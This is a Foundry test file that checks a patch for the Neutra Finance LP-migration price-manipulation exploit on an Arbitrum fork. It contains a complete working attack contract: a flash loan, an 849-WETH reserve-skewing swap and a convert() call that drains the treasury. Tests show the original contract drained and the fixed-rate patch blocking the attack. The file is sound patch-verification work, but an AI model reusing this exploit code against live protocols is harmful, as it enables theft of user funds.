// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.19;

import "forge-std/Test.sol";

// Patch test for the Neutra Finance LP-migration drain (Arbitrum, fork block 117,189,138).
//
// The patched contract is Neutra's `Convert` at 0xdbd3d6…D54d (verified on Arbiscan; source set in
// patch/verified/, patched file in patch/src/contracts/Convert.sol). The fix stops getAmountOut()
// from pricing the incoming LP with the pairs' live reserves: it pays a fixed rate (output-LP wei per
// 1e18 input-LP wei) that governance sets with setRate(). patch/build-runtime.py compiles it with the
// verified settings and writes the runtime etched here.
//
// In the patched tests governance sets the rate the original formula gives for 1e18 old-LP at the
// fork block, read from the original contract before the etch (honest, unmanipulated reserves).
//
// Run: _shared/run_poc.sh 2023-08-NeutraFinance_exp --match-path test/NeutraFinance_patch.sol -vv

interface IERC20Like {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IWETH is IERC20Like {
    function deposit() external payable;
}

interface IPair is IERC20Like {
    function token0() external view returns (address);
    function token1() external view returns (address);
    function getReserves() external view returns (uint112, uint112, uint16, uint16);
    function totalSupply() external view returns (uint256);
    function burn(address to) external returns (uint256, uint256);
}

interface IRouter {
    function addLiquidity(
        address tokenA,
        address tokenB,
        uint256 amountADesired,
        uint256 amountBDesired,
        uint256 amountAMin,
        uint256 amountBMin,
        address to,
        uint256 deadline
    ) external returns (uint256, uint256, uint256);

    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        address referrer,
        uint256 deadline
    ) external;
}

interface IBalancerVault {
    function flashLoan(address recipient, address[] memory tokens, uint256[] memory amounts, bytes memory userData)
        external;
}

interface IConvert {
    function convert(uint256 _amount) external;
    function getAmountOut(uint256 _amount) external view returns (uint256);
    function gov() external view returns (address);
    // added by the patch
    function rate() external view returns (uint256);
    function setRate(uint256 _rate) external;
}

address constant VAULT = 0xBA12222222228d8Ba445958a75a0704d566BF2C8;
IWETH constant WETH = IWETH(0x82aF49447D8a07e3bd95BD0d56f35241523fBab1);
IERC20Like constant NEU = IERC20Like(0xdA51015b73cE11F77A115Bb1b8a7049e02dDEcf0);
IERC20Like constant NEU1 = IERC20Like(0x6609BE1547166D1C4605F3A243FDCFf467e600C3);
IRouter constant ROUTER = IRouter(0xc873fEcbd354f5A56E00E710B90EF4201db2448d);
IConvert constant CONVERT = IConvert(0xdbd3d6040f87A9F822839Cb31195Ad25C2D0D54d);
IPair constant OLD_LP = IPair(0x65eBC8Cfd2aF1D659ef2405a47172830180Ba440); // WETH/NEU
IPair constant NEW_LP = IPair(0x2ea3CA79413C2EC4C1893D5f8C34C16acB2288A4); // NEU1/WETH

/// The DeFiHackLabs attack from test/NeutraFinance_exp.sol (same calls, same amounts, logging
/// removed), moved into its own contract so it can run against both versions.
contract NeutraAttack {
    function run() external {
        address[] memory tokens = new address[](1);
        uint256[] memory amounts = new uint256[](1);
        tokens[0] = address(WETH);
        amounts[0] = 1000 ether;
        IBalancerVault(VAULT).flashLoan(address(this), tokens, amounts, "");
    }

    function receiveFlashLoan(address[] memory, uint256[] memory, uint256[] memory, bytes memory) external {
        require(msg.sender == VAULT, "not vault");
        WETH.approve(address(ROUTER), type(uint256).max);
        address[] memory path = new address[](2);
        path[0] = OLD_LP.token0(); // WETH
        path[1] = OLD_LP.token1(); // NEU
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            0.15 ether, 0, path, address(this), address(this), block.timestamp + 30 minutes
        );
        uint256 neuAmount = NEU.balanceOf(address(this));
        NEU.approve(address(ROUTER), neuAmount);
        ROUTER.addLiquidity(path[0], path[1], 0.15 ether, neuAmount, 0, 0, address(this), block.timestamp + 30 minutes);
        uint256 lpAmount0 = OLD_LP.balanceOf(address(this));
        OLD_LP.approve(address(CONVERT), type(uint256).max);

        // The manipulation: 849 WETH into the thin old pool.
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            849 ether, 0, path, address(this), address(this), block.timestamp + 30 minutes
        );
        CONVERT.convert(lpAmount0);

        // Swap the NEU back, burn the new LP, sell the NEU1, repay.
        NEU.approve(address(ROUTER), type(uint256).max);
        address[] memory path1 = new address[](2);
        path1[0] = path[1];
        path1[1] = path[0];
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            NEU.balanceOf(address(this)), 0, path1, address(this), address(this), block.timestamp + 30 minutes
        );
        NEW_LP.transfer(address(NEW_LP), NEW_LP.balanceOf(address(this)));
        NEW_LP.burn(address(this));
        address[] memory path2 = new address[](2);
        path2[0] = address(NEU1);
        path2[1] = address(WETH);
        NEU1.approve(address(ROUTER), type(uint256).max);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            NEU1.balanceOf(address(this)), 0, path2, address(this), address(this), block.timestamp + 30 minutes
        );
        WETH.transfer(VAULT, 1000 ether);
    }
}

contract NeutraFinancePatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xdbd3d6040f87a9f822839cb31195ad25c2d0d54d.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8547", 117_189_138);
        vm.label(address(CONVERT), "Convert");
        vm.label(address(OLD_LP), "OldLP WETH/NEU");
        vm.label(address(NEW_LP), "NewLP NEU1/WETH");
    }

    /// Etches the patched Convert and has governance set the rate the original formula gives at
    /// the fork block (read from the original code first, with honest reserves).
    function _applyPatch() internal returns (uint256 rate) {
        rate = CONVERT.getAmountOut(1e18);
        vm.etch(address(CONVERT), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
        vm.prank(CONVERT.gov());
        CONVERT.setRate(rate);
    }

    function _deployAttack() internal returns (NeutraAttack) {
        return new NeutraAttack{salt: keccak256("neutra-patch")}();
    }

    /// Mints old LP for `who` the way the attacker did: buy NEU with `wethIn`, add liquidity with `wethIn` + all NEU.
    function _mintOldLp(address who, uint256 wethIn) internal returns (uint256 lp) {
        vm.deal(who, 2 * wethIn);
        vm.startPrank(who);
        WETH.deposit{value: 2 * wethIn}();
        WETH.approve(address(ROUTER), type(uint256).max);
        NEU.approve(address(ROUTER), type(uint256).max);
        address[] memory path = new address[](2);
        path[0] = address(WETH);
        path[1] = address(NEU);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(wethIn, 0, path, who, who, block.timestamp);
        ROUTER.addLiquidity(address(WETH), address(NEU), wethIn, NEU.balanceOf(who), 0, 0, who, block.timestamp);
        vm.stopPrank();
        lp = OLD_LP.balanceOf(who);
    }

    /// Control: the original Convert hands the attacker almost the whole new-LP treasury.
    function test_vulnerable_treasuryDrained() public {
        uint256 treasuryBefore = NEW_LP.balanceOf(address(CONVERT));
        NeutraAttack attack = _deployAttack();
        attack.run();
        uint256 profit = WETH.balanceOf(address(attack));
        uint256 treasuryAfter = NEW_LP.balanceOf(address(CONVERT));
        emit log_named_decimal_uint("vulnerable: Convert new-LP before", treasuryBefore, 18);
        emit log_named_decimal_uint("vulnerable: Convert new-LP after", treasuryAfter, 18);
        emit log_named_decimal_uint("vulnerable: attacker WETH profit", profit, 18);
        assertGt(profit, 23 ether, "attacker nets > 23 WETH");
        assertLt(treasuryAfter, 1 ether, "treasury drained");
    }

    /// The same attack on the patched code: convert pays the fixed rate, the attack cannot repay
    /// the flash loan, the whole transaction reverts and the treasury keeps its new LP.
    function test_patched_exploitBlocked() public {
        uint256 rate = _applyPatch();
        uint256 treasuryBefore = NEW_LP.balanceOf(address(CONVERT));
        uint256 oldLpBefore = OLD_LP.balanceOf(address(CONVERT));
        emit log_named_decimal_uint("patched: rate (new-LP per old-LP)", rate, 18);
        NeutraAttack attack = _deployAttack();
        vm.expectRevert(bytes("ERC20: transfer amount exceeds balance"));
        attack.run();
        assertEq(NEW_LP.balanceOf(address(CONVERT)), treasuryBefore, "treasury keeps its new LP");
        assertEq(OLD_LP.balanceOf(address(CONVERT)), oldLpBefore, "no old LP taken in");
        assertEq(WETH.balanceOf(address(attack)), 0, "attacker keeps nothing");
        emit log_named_decimal_uint("patched: Convert new-LP after", NEW_LP.balanceOf(address(CONVERT)), 18);
    }

    /// The fix in isolation: inflating the old pool's WETH reserve (the attack's 849-WETH swap)
    /// no longer changes what convert() pays. Without repaying anything, the attacker's own LP
    /// sliver buys only its fixed-rate amount, not the treasury.
    function test_patched_payoutIgnoresSpotReserves() public {
        uint256 rate = _applyPatch();
        address user = makeAddr("manipulator");
        uint256 lp = _mintOldLp(user, 0.15 ether);
        uint256 quoteBefore = CONVERT.getAmountOut(lp);

        vm.deal(user, 849 ether);
        vm.startPrank(user);
        WETH.deposit{value: 849 ether}();
        address[] memory path = new address[](2);
        path[0] = address(WETH);
        path[1] = address(NEU);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(849 ether, 0, path, user, user, block.timestamp);
        (uint256 r0,,,) = OLD_LP.getReserves();
        emit log_named_decimal_uint("old-pool WETH reserve after the 849 WETH swap", r0, 18);
        assertEq(CONVERT.getAmountOut(lp), quoteBefore, "quote unchanged by the swap");

        uint256 treasuryBefore = NEW_LP.balanceOf(address(CONVERT));
        OLD_LP.approve(address(CONVERT), lp);
        CONVERT.convert(lp);
        vm.stopPrank();

        uint256 got = NEW_LP.balanceOf(user);
        emit log_named_decimal_uint("old LP converted", lp, 18);
        emit log_named_decimal_uint("new LP paid (patched)", got, 18);
        assertEq(got, lp * rate / 1e18, "paid at the fixed rate");
        assertEq(NEW_LP.balanceOf(address(CONVERT)), treasuryBefore - got);
        assertLt(got, 11 ether, "about 10.7 new LP, not the 951.74 of the attack");
    }

    /// Functionality: an honest migrator at unmanipulated reserves gets what the original formula
    /// would have paid (within rounding), and the governance controls behave.
    function test_patched_honestMigrationStillWorks() public {
        address alice = makeAddr("alice");
        uint256 lp = _mintOldLp(alice, 1 ether);
        // Original formula at this state, evaluated on the original code before the etch.
        uint256 originalQuote = CONVERT.getAmountOut(lp);
        uint256 rate = _applyPatch();

        vm.startPrank(alice);
        OLD_LP.approve(address(CONVERT), lp);
        CONVERT.convert(lp);
        vm.stopPrank();

        uint256 got = NEW_LP.balanceOf(alice);
        emit log_named_decimal_uint("alice old LP", lp, 18);
        emit log_named_decimal_uint("original formula quote", originalQuote, 18);
        emit log_named_decimal_uint("patched payout", got, 18);
        assertEq(got, lp * rate / 1e18);
        assertGe(OLD_LP.balanceOf(address(CONVERT)), lp, "old LP taken in");
        // The rate was read at this same (honest) state, so the two agree up to rounding.
        assertApproxEqRel(got, originalQuote, 1e12);

        // Only governance sets the rate.
        vm.expectRevert(bytes("Governable: forbidden"));
        vm.prank(alice);
        CONVERT.setRate(1);

        // Without a rate set, convert refuses to pay instead of paying zero.
        vm.prank(CONVERT.gov());
        CONVERT.setRate(0);
        vm.expectRevert(bytes("rate not set"));
        CONVERT.getAmountOut(1e18);
    }
}
